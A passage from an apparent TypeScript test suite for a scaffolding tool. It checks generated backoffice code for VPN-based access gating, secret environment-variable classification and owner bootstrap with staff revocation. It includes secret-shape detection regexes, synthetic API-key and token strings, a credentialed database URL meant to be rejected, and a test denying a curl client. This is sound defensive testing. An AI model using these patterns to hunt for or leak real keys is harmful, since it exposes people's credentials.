    if (relPath.endsWith('.mjs')) {
      execFileSync(process.execPath, ['--input-type=module', '--check'], {
        input: fileContent,
        stdio: 'pipe',
      })
    }
  }
  assert.match(files.get('apps/backoffice/proxy.ts')!, /evaluateBackofficeVpnAccessAsync/)
  assert.match(files.get('apps/backoffice/app/page.tsx')!, /await evaluateBackofficeVpnAccessAsync/)
  assert.match(files.get('apps/backoffice/app/privacy/page.tsx')!, /anonymized \/24 IPv4 and \/48 IPv6/)
  assert.match(
    files.get('apps/backoffice/app/api/auth/[action]/route.ts')!,
    /A verified WebAuthn Passkey assertion is required\./
  )
  assert.match(
    files.get('apps/backoffice/app/api/auth/callback/google/route.ts')!,
    /\/vpn-required/
  )
  assert.match(
    files.get('apps/backoffice/lib/backoffice-session-server.ts')!,
    /BACKOFFICE_OWNER_PASSWORD_HASH/
  )

  const bpMd = buildBackofficeBlueprintMarkdown({
    brandName: 'Acme Cloud',
    repoName: 'acme-cloud',
    presetCode: 'b44FiwNyC',
    defaultTheme: 'dark',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(bpMd, /pnpm backoffice:provision --vercel --verify-live/)
  assert.match(bpMd, /devices:core:read/)

  // Dynamically import generated VPN module to verify Tier 1, Tier 2 DNS64/NAT64, & per-OS 4s revocation
  const tmpDir = mkdtempSync(join(tmpdir(), 'eggy-core-bo-vpn-'))
  try {
    const vpnPath = join(tmpDir, 'vpn-access.ts')
    writeFileSync(vpnPath, buildBackofficeVpnModuleTs(), 'utf8')
    const vpnMod = (await import(pathToFileURL(vpnPath).href)) as {
      clearTailscaleControlPlaneCacheForTests: () => void
      evaluateBackofficeVpnAccessAsync: (
        req: { url: string; headers: Record<string, string> },
        env: Record<string, string>,
        opts: {
          fetchImpl: typeof fetch
          resolveTxtImpl: (h: string) => Promise<string[][]>
          nowMs: number
        }
      ) => Promise<{ allowed: boolean; reason: string }>
    }
    vpnMod.clearTailscaleControlPlaneCacheForTests()

    let macOnline = true
    const mockFetch: typeof fetch = async (url) => {
      if (String(url).includes('/oauth/token')) {
        return new Response(JSON.stringify({ access_token: 'tok_live', expires_in: 3600 }), {
          status: 200,
        })
      }
      return new Response(
        JSON.stringify({
          devices: [
            {
              authorized: true,
              connectedToControl: macOnline,
              user: 'owner@acme.example',
              os: 'macOS',
              clientConnectivity: { endpoints: ['140.213.15.35:41641'] },
            },
            {
              authorized: true,
              connectedToControl: true,
              user: 'owner@acme.example',
              os: 'iOS',
              clientConnectivity: { endpoints: ['[2400:9800:a419:e266::1]:41641'] },
            },
          ],
        }),
        { status: 200 }
      )
    }

    const queried: string[] = []
    const mockTxt = async (host: string): Promise<string[][]> => {
      queried.push(host)
      if (
        host === '45.215.112.origin.asn.cymru.com' ||
        host === '15.213.140.origin.asn.cymru.com' ||
        host === '9.1.4.a.0.0.8.9.0.0.4.2.origin6.asn.cymru.com'
      ) {
        return [['24203 | 112.215.0.0/16 | ID | apnic | 2008-01-01']]
      }
      return []
    }

    const env = {
      NODE_ENV: 'production',
      VERCEL: '1',
      BACKOFFICE_REQUIRE_VPN: '1',
      BACKOFFICE_SUPERADMIN_EMAILS: 'owner@acme.example',
      BACKOFFICE_TAILSCALE_ALLOW_PUBLIC_ENDPOINTS: '1',
      BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN: '1',
      BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET: fakeOAuthSecret,
    }

    // Default path without BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1 strictly enforces exact-IP Tier 1 only
    const defaultNoCgnatAsn = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: {
          'x-vercel-forwarded-for': '112.215.45.173',
          'x-vercel-ip-country': 'ID',
          'sec-ch-ua-platform': '"macOS"',
        },
      },
      { ...env, BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN: '0' },
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 1_998_500 }
    )
    assert.equal(defaultNoCgnatAsn.allowed, false)

    // Omitting explicit BACKOFFICE_TAILSCALE_ALLOW_PUBLIC_ENDPOINTS=1 fails closed
    const optInMissing = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: { 'x-vercel-forwarded-for': '140.213.15.35', 'sec-ch-ua-platform': '"macOS"' },
      },
      {
        NODE_ENV: 'production',
        VERCEL: '1',
        BACKOFFICE_REQUIRE_VPN: '1',
        BACKOFFICE_SUPERADMIN_EMAILS: 'owner@acme.example',
        BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET: fakeOAuthSecret,
      },
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 1_999_000 }
    )
    assert.equal(optInMissing.allowed, false)

    // Unverified forwarding header without VERCEL/TRUST_PROXY fails closed
    const unverifiedIngress = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: { 'x-forwarded-for': '140.213.15.35', 'sec-ch-ua-platform': '"macOS"' },
      },
      {
        NODE_ENV: 'production',
        BACKOFFICE_REQUIRE_VPN: '1',
        BACKOFFICE_SUPERADMIN_EMAILS: 'owner@acme.example',
        BACKOFFICE_TAILSCALE_ALLOW_PUBLIC_ENDPOINTS: '1',
        BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET: fakeOAuthSecret,
      },
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 1_999_500 }
    )
    assert.equal(unverifiedIngress.allowed, false)

    const tier1 = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: { 'x-vercel-forwarded-for': '140.213.15.35', 'sec-ch-ua-platform': '"macOS"' },
      },
      env,
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 2_000_000 }
    )
    assert.equal(tier1.allowed, true)
    assert.equal(tier1.reason, 'tailscale_control_plane_endpoint')
    assert.equal(queried.length, 0)

    const tier2Mac = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: {
          'x-vercel-forwarded-for': '112.215.45.173',
          'x-vercel-ip-country': 'ID',
          'sec-ch-ua-platform': '"macOS"',
        },
      },
      env,
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 2_000_500 }
    )
    assert.equal(tier2Mac.allowed, true)
    assert.equal(tier2Mac.reason, 'tailscale_control_plane_cgnat_asn')
    assert.equal(queried.some((q) => q.includes('173')), false)

    // Dual-SIM iPhone IPv6 NAT64 -> IPv4 egress on same ASN (AS24203 ID)
    const tier2Ios = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: {
          'x-vercel-forwarded-for': '112.215.45.173',
          'x-vercel-ip-country': 'ID',
          'user-agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15',
        },
      },
      env,
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 2_000_600 }
    )
    assert.equal(tier2Ios.allowed, true)
    assert.equal(tier2Ios.reason, 'tailscale_control_plane_cgnat_asn')

    // Strict exact IP mode disables Tier 2
    const strictDenied = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: {
          'x-vercel-forwarded-for': '112.215.45.173',
          'sec-ch-ua-platform': '"macOS"',
        },
      },
      { ...env, BACKOFFICE_TAILSCALE_STRICT_EXACT_IP: '1' },
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 2_000_700 }
    )
    assert.equal(strictDenied.allowed, false)

    // Headless client denied even on exact IP when device.os is concrete
    const headlessDenied = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: { 'x-vercel-forwarded-for': '140.213.15.35', 'user-agent': 'curl/8.7.1' },
      },
      env,
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 2_000_800 }
    )
    assert.equal(headlessDenied.allowed, false)

    // First disconnect on macOS revokes within 4s while iOS stays connected on same ASN
    macOnline = false
    const macRevoked = await vpnMod.evaluateBackofficeVpnAccessAsync(
      {
        url: 'https://backoffice.acme.example/login',
        headers: {
          'x-vercel-forwarded-for': '112.215.45.173',
          'x-vercel-ip-country': 'ID',
          'sec-ch-ua-platform': '"macOS"',
        },
      },
      env,
      { fetchImpl: mockFetch, resolveTxtImpl: mockTxt, nowMs: 2_005_000 }
    )
    assert.equal(macRevoked.allowed, false)
    assert.equal(macRevoked.reason, 'public_ip_denied')
  } finally {
    rmSync(tmpDir, { recursive: true, force: true })
  }

  // Verify secret-env-policy rejects client-prefixed secret names & preserves unrequested Vercel targets via PATCH
  const {
    assertNoClientExposedSecret,
    classifyEnvVariable,
    isPublicClientEnvKey,
    isSecretOrSensitiveEnvKey,
    upsertVercelEnvVarPrivate,
  } = await import('../src/blueprints/secret-env-policy.ts')
  assert.equal(isPublicClientEnvKey('NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY'), false)
  assert.equal(isSecretOrSensitiveEnvKey('NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY'), true)
  assert.equal(classifyEnvVariable('NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY').isSecret, true)
  assert.throws(() => assertNoClientExposedSecret('NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY'))
  assert.equal(isPublicClientEnvKey('NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY'), true)

  const patchBodies: Array<{ url: string; method: string; body?: string }> = []
  const patchResult = await upsertVercelEnvVarPrivate({
    token: 'vtok_test',
    projectRef: 'prj_test',
    key: 'AUTH_SECRET',
    value: 's'.repeat(40),
    targets: ['production', 'preview'],
    reconcileExisting: true,
    fetchFn: async (url, init) => {
      const m = String(init?.method || 'GET').toUpperCase()
      patchBodies.push({ url: String(url), method: m, body: init?.body ? String(init.body) : undefined })
      if (m === 'GET') {
        return new Response(
          JSON.stringify({
            envs: [
              {
                id: 'env_combined_1',
                key: 'AUTH_SECRET',
                type: 'sensitive',
                target: ['production', 'preview', 'development'],
              },
            ],
          }),
          { status: 200 }
        )
      }
      return new Response(JSON.stringify({ ok: true }), { status: 200 })
    },
  })
  assert.equal(patchResult.ok, true)
  assert.equal(patchBodies.some((r) => r.method === 'DELETE'), false)
  const patchReq = patchBodies.find((r) => r.method === 'PATCH')
  assert.ok(patchReq)
  assert.deepEqual(JSON.parse(patchReq.body || '{}'), { target: ['development'] })

  // Anthropic & OpenAI provider keys must be classified as sensitive even under explicit/forced plain keys
  const { resolveVercelEnvType } = await import('../src/blueprints/secret-env-policy.ts')
  const syntheticAntKey = `${'sk'}-${'ant'}-${'a'.repeat(24)}`
  const syntheticProjKey = `${'sk'}-${'proj'}-${'b'.repeat(24)}`
  assert.equal(isSecretOrSensitiveEnvKey('ANTHROPIC_NOTES', syntheticAntKey), true)
  assert.equal(resolveVercelEnvType('CUSTOM_PLAIN', { value: syntheticProjKey, forcePlain: true }), 'sensitive')

  // Generated scaffold secret-env-policy.ts must guard Coolify & Netlify payloads against secret-shaped values under public keys
  const { buildSecretEnvPolicyScaffoldTs } = await import('../src/blueprints/secret-env-policy.ts')
  const scaffoldSource = buildSecretEnvPolicyScaffoldTs()
  assert.match(scaffoldSource, /sk-\(\?:ant\|proj\|svcacct\)-/)
  const scaffoldDir = mkdtempSync(join(tmpdir(), 'eggy-core-secret-policy-'))
  try {
    const modPath = join(scaffoldDir, 'secret-env-policy.ts')
    writeFileSync(modPath, scaffoldSource, 'utf8')
    const scMod = (await import(pathToFileURL(modPath).href)) as {
      buildCoolifyEnvVarPayload: (k: string, v: string) => { is_build_time: boolean; is_shown_once: boolean }
      buildNetlifyEnvVarPayload: (k: string, v: string) => { is_secret: boolean; scopes: readonly string[] }
      isSecretOrSensitiveEnvKey: (k: string, v?: string) => boolean
      resolveVercelEnvType: (k: string, opts?: { value?: string; forcePlain?: boolean }) => string
    }
    assert.equal(
      scMod.buildCoolifyEnvVarPayload('NEXT_PUBLIC_APP_URL', 'https://acme.example').is_build_time,
      true
    )
    assert.throws(() =>
      scMod.buildCoolifyEnvVarPayload('NEXT_PUBLIC_CONFIG', 'postgres://u:p@db.example:5432/app')
    )
    assert.equal(
      scMod.buildNetlifyEnvVarPayload('NEXT_PUBLIC_APP_URL', 'https://acme.example').is_secret,
      false
    )
    assert.throws(() =>
      scMod.buildNetlifyEnvVarPayload('NEXT_PUBLIC_FOO', `${'ghp'}_${'z'.repeat(24)}`)
    )
    assert.equal(scMod.isSecretOrSensitiveEnvKey('CUSTOM_PLAIN', syntheticAntKey), true)
    assert.equal(scMod.resolveVercelEnvType('CUSTOM_PLAIN', { value: syntheticProjKey, forcePlain: true }), 'sensitive')
  } finally {
    rmSync(scaffoldDir, { recursive: true, force: true })
  }

  // Generated backoffice scaffold must harden Lua staff guards, atomic legacy migration, and TOCTOU password binding
  const boFiles = new Map(
    buildRunnableBackofficeAppFiles({
      repoName: 'acme-app',
      brandName: 'Acme',
      description: 'Acme Backoffice',
      prodOrigin: 'https://acme.example',
      shadcn: createDefaultShadcnConfiguration(),
    })
  )
  const sessionServer = boFiles.get('apps/backoffice/lib/backoffice-session-server.ts') || ''
  assert.match(sessionServer, /pcall\(cjson\.decode, raw\)/)
  assert.match(sessionServer, /ERR_CANNOT_REMOVE_LAST_STAFF/)
  assert.match(sessionServer, /STAFF_MIGRATE_LEGACY_LUA/)
  assert.match(sessionServer, /ALREADY_MIGRATED/)
  assert.match(sessionServer, /const requestedId = \(account \?\? staffAccounts\[0\]\)\?\.id/)
  const authRoute = boFiles.get('apps/backoffice/app/api/auth/[action]/route.ts') || ''
  assert.match(authRoute, /updateStaffPassword\(newPassword, targetStaff,/)

  // Backoffice owner bootstrap preserves other staff + revocations; provisioner syncs CGNAT opt-in; dockerignore excludes staff store
  const boScaffoldMod = await import('../src/blueprints/backoffice-scaffold.ts')
  const backendPresetMod = await import('../src/backend-preset.ts')
  assert.match(backendPresetMod.buildBackendDockerignoreContent(), /^\.eggy-backoffice-staff\.json$/m)
  assert.match(backendPresetMod.buildBackendDockerignoreContent(), /^\.eggy-backoffice-staff\.json\.\*$/m)
  const provSrc = boScaffoldMod.buildBackofficeProvisionScriptMjs({
    brandName: 'Acme',
    repoName: 'acme',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(provSrc, /BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN:\s*allowCgnatAsn/)

  const bootDir = mkdtempSync(join(tmpdir(), 'eggy-core-bo-boot-'))
  try {
    mkdirSync(join(bootDir, 'scripts'), { recursive: true })
    const scriptPath = join(bootDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
    writeFileSync(
      scriptPath,
      boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
        brandName: 'Acme',
        backofficeOrigin: 'https://backoffice.acme.example',
      }),
      'utf8'
    )
    const storePath = join(bootDir, '.eggy-backoffice-staff.json')
    writeFileSync(
      storePath,
      JSON.stringify({
        staff: [
          {
            id: 'bo_owner_01',
            name: 'Owner',
            username: 'owner',
            email: 'owner@acme.example',
            role: 'superadmin',
            passwordHash: 'scrypt$16384$8$1$00$00',
            totpSecretHex: 'a'.repeat(40),
          },
          {
            id: 'bo_staff_02',
            name: 'Analyst',
            username: 'analyst',
            email: 'analyst@acme.example',
            role: 'support',
            passwordHash: 'scrypt$16384$8$1$11$11',
            totpSecretHex: 'b'.repeat(40),
          },
        ],
        removedStaffIds: ['bo_removed_99'],
        revokedStaffBefore: { bo_staff_02: 1700000000000 },
        revokedSessionIds: ['sid_revoked_1'],
        consumedMfaChallenges: { chal_spent_1: Date.now() + 60_000 },
        consumedRecoveryReceipts: {
          chal_rc_owner: {
            staffId: 'bo_owner_01',
            codeHash: 'h_owner',
            sid: 'sid_owner',
            expiresAtMs: Date.now() + 60_000,
          },
          chal_rc_staff: {
            staffId: 'bo_staff_02',
            codeHash: 'h_staff',
            sid: 'sid_staff',
            expiresAtMs: Date.now() + 60_000,
          },
        },
        usedPasswordResetJtis: { jti_used_1: Date.now() + 60_000 },
        webauthnPasskeys: {
          bo_owner_01: [{ id: 'pk_1', credentialId: 'cred_old', publicKeySpkiBase64: 'spki', signCount: 1 }],
          bo_staff_02: [{ id: 'pk_2', credentialId: 'cred_staff', publicKeySpkiBase64: 'spki2', signCount: 1 }],
        },
      }),
      'utf8'
    )
    execFileSync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
    })
    const updated = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; email: string }>
      removedStaffIds: string[]
      revokedStaffBefore: Record<string, number>
      revokedSessionIds: string[]
      consumedMfaChallenges: Record<string, number>
      consumedRecoveryReceipts: Record<string, { staffId: string }>
      usedPasswordResetJtis: Record<string, number>
    }
    assert.equal(updated.staff.length, 2)
    assert.equal(updated.staff[0]?.id, 'bo_owner_01')
    assert.equal(updated.staff[1]?.id, 'bo_staff_02')
    assert.deepEqual(updated.removedStaffIds, ['bo_removed_99'])
    assert.deepEqual(updated.revokedStaffBefore, { bo_staff_02: 1700000000000 })
    assert.deepEqual(updated.revokedSessionIds, ['sid_revoked_1'])
    assert.ok(updated.consumedMfaChallenges.chal_spent_1 > 0)
    assert.equal(updated.consumedRecoveryReceipts.chal_rc_owner?.staffId, 'bo_owner_01')
    assert.equal(updated.consumedRecoveryReceipts.chal_rc_staff?.staffId, 'bo_staff_02')
    assert.ok(updated.usedPasswordResetJtis.jti_used_1 > 0)

    // Owner replacement allocates fresh ID, retires old owner, removes old owner passkeys & receipt, and preserves other staff metadata
    execFileSync(process.execPath, [scriptPath, '--email', 'successor@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
    })
    const replaced = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; email: string }>
      removedStaffIds: string[]
      consumedMfaChallenges: Record<string, number>
      consumedRecoveryReceipts: Record<string, { staffId: string }>
      webauthnPasskeys: Record<string, unknown>
    }
    assert.equal(replaced.staff[0]?.email, 'successor@acme.example')
    assert.notEqual(replaced.staff[0]?.id, 'bo_owner_01')
    assert.ok(replaced.removedStaffIds.includes('bo_owner_01'))
    assert.ok(replaced.consumedMfaChallenges.chal_spent_1 > 0)
    assert.equal(replaced.consumedRecoveryReceipts.chal_rc_owner, undefined)
    assert.equal(replaced.consumedRecoveryReceipts.chal_rc_staff?.staffId, 'bo_staff_02')
    assert.equal(replaced.webauthnPasskeys.bo_owner_01, undefined)
    assert.ok(Array.isArray(replaced.webauthnPasskeys.bo_staff_02))

    // 2nd owner rotation also replaces bo_owner_2 (never leaving prior owner active as superadmin)
    const secondOwnerId = replaced.staff[0]!.id
    execFileSync(process.execPath, [scriptPath, '--email', 'third@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
    })
    const rotatedTwice = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; email: string; role: string }>
      removedStaffIds: string[]
    }
    assert.equal(rotatedTwice.staff.length, 2)
    assert.equal(rotatedTwice.staff[0]?.email, 'third@acme.example')
    assert.notEqual(rotatedTwice.staff[0]?.id, secondOwnerId)
    assert.ok(rotatedTwice.removedStaffIds.includes(secondOwnerId))

    // Promoting an existing non-owner staff record to owner mints a fresh bo_owner_<N> identity, sets username='owner', retires old owner & old staff ID, and preserves invited bo_<uuid> superadmin colleagues
    writeFileSync(
      storePath,
      JSON.stringify([
        { id: 'bo_owner_01', email: 'old@acme.example', role: 'superadmin', passwordHash: 'scrypt$16384$8$1$00$00' },
        { id: 'bo_cto_99', email: 'cto@acme.example', role: 'superadmin', passwordHash: 'scrypt$16384$8$1$22$22' },
        { email: 'analyst@acme.example', role: 'support', passwordHash: 'scrypt$16384$8$1$11$11' },
      ]),
      'utf8'
    )
    execFileSync(process.execPath, [scriptPath, '--email', 'analyst@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
    })
    const deduped = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; email: string; role: string; username: string }>
      removedStaffIds: string[]
      revokedStaffBefore: Record<string, number>
    }
    assert.equal(deduped.staff.length, 2)
    assert.equal(deduped.staff.find((s) => s.email === 'analyst@acme.example')?.id, 'bo_owner_02')
    assert.equal(deduped.staff.find((s) => s.email === 'analyst@acme.example')?.role, 'superadmin')
    assert.equal(deduped.staff.find((s) => s.email === 'analyst@acme.example')?.username, 'owner')
    assert.equal(deduped.staff.find((s) => s.email === 'cto@acme.example')?.id, 'bo_cto_99')
    assert.ok(deduped.removedStaffIds.includes('bo_owner_01'))
    assert.ok(deduped.removedStaffIds.includes('bo_staff_1'))
    assert.ok(!deduped.removedStaffIds.includes('bo_cto_99'))
    assert.ok(deduped.revokedStaffBefore.bo_owner_01 > 0)
    assert.ok(deduped.revokedStaffBefore.bo_staff_1 > 0)

    // Idempotent re-run with same owner email preserves bo_owner_02 identity and invited bo_cto_99 superadmin colleague
    const preRerunSnap = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<Record<string, unknown>>
    }
    const ownerEntry = preRerunSnap.staff.find((s) => s.id === 'bo_owner_02')!
    ownerEntry.totpEnabled = true
    writeFileSync(storePath, JSON.stringify(preRerunSnap, null, 2), 'utf8')
    execFileSync(process.execPath, [scriptPath, '--email', 'analyst@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
    })
    const afterSameOwnerRerun = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; email: string; totpEnabled?: boolean }>
    }
    assert.equal(afterSameOwnerRerun.staff.find((s) => s.email === 'analyst@acme.example')?.id, 'bo_owner_02')
    assert.equal(afterSameOwnerRerun.staff.find((s) => s.email === 'analyst@acme.example')?.totpEnabled, true)
    assert.equal(afterSameOwnerRerun.staff.find((s) => s.email === 'cto@acme.example')?.id, 'bo_cto_99')

    // Bootstrap script supports atomic Upstash Redis EVAL Lua bootstrap (with anti-SSRF URL validation) and single-file atomic local store without sidecar journals or Atomics.wait spinlocks
    const bootstrapScriptSource = readFileSync(scriptPath, 'utf8')
    assert.doesNotMatch(bootstrapScriptSource, /\/pipeline/)
    assert.doesNotMatch(bootstrapScriptSource, /pending-owner\.json/)
    assert.doesNotMatch(bootstrapScriptSource, /\.commit\.json/)
    assert.doesNotMatch(bootstrapScriptSource, /writeAtomic0600\([^)]*\.(?:mfa|webauthn)\.json/)
    assert.match(bootstrapScriptSource, /STAFF_STORE_PATH\}\.webauthn\.json/)
    assert.doesNotMatch(bootstrapScriptSource, /Atomics\.wait/)
    assert.match(bootstrapScriptSource, /OWNER_BOOTSTRAP_UPSTASH_LUA/)
    assert.match(bootstrapScriptSource, /validateUpstashRestUrl/)
    assert.match(bootstrapScriptSource, /hasValidOwnerPid \? isLockPidDead\(ownerPid\) : ageMs > 30000/)
    assert.match(bootstrapScriptSource, /writeAtomic0600/)
    assert.match(bootstrapScriptSource, /resolveWorkspaceRoot/)
    assert.match(sessionServer, /verifyActorAndResolveRole/)
    assert.match(sessionServer, /interface StaffActorAuthGuard/)
    assert.match(sessionServer, /ERR_SUPERADMIN_REQUIRED/)
    assert.match(sessionServer, /initialBootstrapOwnerBaselineJson/)
    assert.match(sessionServer, /You cannot change your own Backoffice role\./)
    assert.match(sessionServer, /You cannot remove your own Backoffice account\./)
    assert.doesNotMatch(sessionServer, /MFA_STATE_STORE_PATH/)
    assert.doesNotMatch(sessionServer, /WEBAUTHN_STORE_PATH/)
    assert.doesNotMatch(sessionServer, /Atomics\.wait/)
    assert.match(sessionServer, /webauthnPasskeys: Object\.fromEntries\(staffWebauthnPasskeys\.entries\(\)\)/)
    assert.match(sessionServer, /sessionVersion/)
    assert.match(sessionServer, /lastUsedTotpStep/)
    assert.match(sessionServer, /resolveWebAuthnPublicUrl/)
    assert.match(sessionServer, /ERR_TOTP_SECRET_INVALID/)
    assert.match(sessionServer, /rec\.expiresAtMs <= nowMs \|\| removedStaffIds\.has\(rec\.staffId\)/)
    assert.match(sessionServer, /stripped\.length >= 2 && \/\^\[A-Z2-7\]\+\$\/i\.test\(stripped\) \? stripped\.toUpperCase\(\) : ''/)
    assert.equal(sessionServer.includes('eggy-backoffice-totp-fallback'), false)
    assert.match(sessionServer, /verifyTotpCode\(/)
    assert.match(sessionServer, /APP_URL: configuredBackofficeUrl/)
    assert.match(sessionServer, /cutoff !== undefined && parsed\.issuedAtMs !== undefined && parsed\.issuedAtMs <= cutoff/)
    assert.match(sessionServer, /\[\^?0-9a-f\]\+\$\/i/)
    assert.match(sessionServer, /resolveBackofficeWorkspaceRoot/)
    assert.match(bootstrapScriptSource, /join\(ROOT, 'apps', 'backoffice', '\.env'\)/)
    assert.match(bootstrapScriptSource, /join\(ROOT, '\.env\.local'\)/)
    assert.match(bootstrapScriptSource, /assertStaffStoreExcludedFromDockerContext/)
    const { buildBackendDockerignoreContent } = await import('../src/backend-preset.ts')
    const backendDockerignore = buildBackendDockerignoreContent()
    assert.match(backendDockerignore, /^\*\*\/\*\.pending-owner\.json$/m)
    assert.match(backendDockerignore, /^\*\*\/\.eggy-backoffice-staff\.json\.\*$/m)
    const { buildVerifySecurityScriptMjs } = await import('../src/blueprints/autopilot-and-tests.ts')
    const verifySecScript = buildVerifySecurityScriptMjs('acme-app')
    assert.match(verifySecScript, /FORBIDDEN_TRACKED_RUNTIME_STORE_RE/)
    assert.match(verifySecScript, /collectConfiguredStaffStorePaths/)
    assert.match(verifySecScript, /git ls-files failed; tracked-file checks could not run\./)
    assert.match(verifySecScript, /eggy-backoffice-staff/)

    // Live-PID lock older than 30s must NOT be broken by bootstrap (prevents overwriting a resumed owner/runtime write)
    const lockFilePath = `${storePath}.lock`
    writeFileSync(lockFilePath, `${process.pid}:${Date.now() - 120_000}:live_owner`, 'utf8')
    assert.throws(
      () => {
        execFileSync(process.execPath, [scriptPath, '--email', 'analyst@acme.example'], {
          cwd: bootDir,
          encoding: 'utf8',
          stdio: 'pipe',
        })
      },
      /Timed out waiting for exclusive lock/
    )
    assert.equal(existsSync(lockFilePath), true, 'live-PID lock must remain untouched')
    rmSync(lockFilePath, { force: true })

    // Generated IDs never collide with an existing bo_staff_1 entry
    writeFileSync(
      storePath,
      JSON.stringify([
        { id: 'bo_staff_1', email: 'first@acme.example', role: 'support', passwordHash: 'scrypt$16384$8$1$00$00' },
        { email: 'second@acme.example', role: 'support', passwordHash: 'scrypt$16384$8$1$11$11' },
      ]),
      'utf8'
    )
    execFileSync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
    })
    const noCollision = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; email: string }>
    }
    const ids = noCollision.staff.map((s) => s.id)
    assert.equal(new Set(ids).size, noCollision.staff.length)
    assert.ok(ids.includes('bo_staff_1'))
    assert.ok(ids.includes('bo_staff_2'))

    // Scaffold MFA verification must bind pending challenge cookie, enforce lockout, consume recovery codes atomically, and verify phone OTP delivery
    assert.match(sessionServer, /STAFF_MFA_ATTEMPT_LUA/)
    assert.match(sessionServer, /consume_recovery_code/)
    assert.match(sessionServer, /ERR_RECOVERY_CODE_INVALID/)
    assert.match(sessionServer, /deliverBackofficePhoneOtp/)
    assert.match(sessionServer, /isStaffMfaAccountLocked/)
    assert.match(sessionServer, /verifyAndCompleteStaffMfaChallenge/)
    assert.match(sessionServer, /export function createStaffSessionId\(staffId: string\): string/)
    assert.match(sessionServer, /authGuard\?: StaffAuthGuard/)
    assert.match(sessionServer, /status: 'auth_stale'/)
    assert.match(authRoute, /setBackofficeMfaChallengeCookie\(res, staff\)/)
    assert.match(authRoute, /verifyAndCompleteStaffMfaChallenge\(rawChallenge, code\)/)
    assert.match(authRoute, /verification\.status === 'locked'/)
    assert.match(authRoute, /deliverBackofficePhoneOtp\(pendingStaff, channel, code\)/)
    assert.match(authRoute, /createStaffSessionId\(verification\.staffId\)/)
    assert.match(authRoute, /confirmBackofficePhoneEnrollment\(rawEnroll, targetStaff\.id, code, \{/)
    assert.match(authRoute, /result\.status === 'auth_stale'/)

    // Unreadable/corrupted staff store aborts without overwriting existing file
    writeFileSync(storePath, '{corrupted', 'utf8')
    assert.throws(() => {
      execFileSync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
        cwd: bootDir,
        encoding: 'utf8',
        stdio: 'pipe',
      })
    })
    assert.equal(readFileSync(storePath, 'utf8'), '{corrupted')
  } finally {
    rmSync(bootDir, { recursive: true, force: true })
  }
})

test('buildCodeRabbitYamlContent and core .coderabbit.yaml use quiet major-blocking v2 auto-approvals without deprecated keys', () => {
  const proYaml = buildCodeRabbitYamlContent({
    reviewer: { provider: 'coderabbit', plan: 'free', reviewDrafts: false },
    mainBranch: 'main',
    devBranch: 'dev',
    releaseBranch: 'release/v*',
    hotfixBranch: 'hotfix/v*',
    isPublic: true,
  })
  assert.match(proYaml, /profile:\s*"quiet"/)
  assert.match(proYaml, /auto_approvals:\n\s+enabled:\s*true\n\s+min_blocking_severity:\s*"major"\n\s+approve_on_skipped_review:\s*false/)
  assert.match(proYaml, /collapse_walkthrough:\s*true/)
  assert.match(proYaml, /abort_on_close:\s*true/)
  assert.match(proYaml, /\^release\/v\.\+\$/)
  assert.match(proYaml, /\^hotfix\/v\.\+\$/)
  assert.match(proYaml, /dotenvLint:\n\s+enabled:\s*false/)
  assert.match(proYaml, /languagetool:\n\s+enabled:\s*false/)
  assert.match(proYaml, /learnings:\n\s+scope:\s*"global"/)
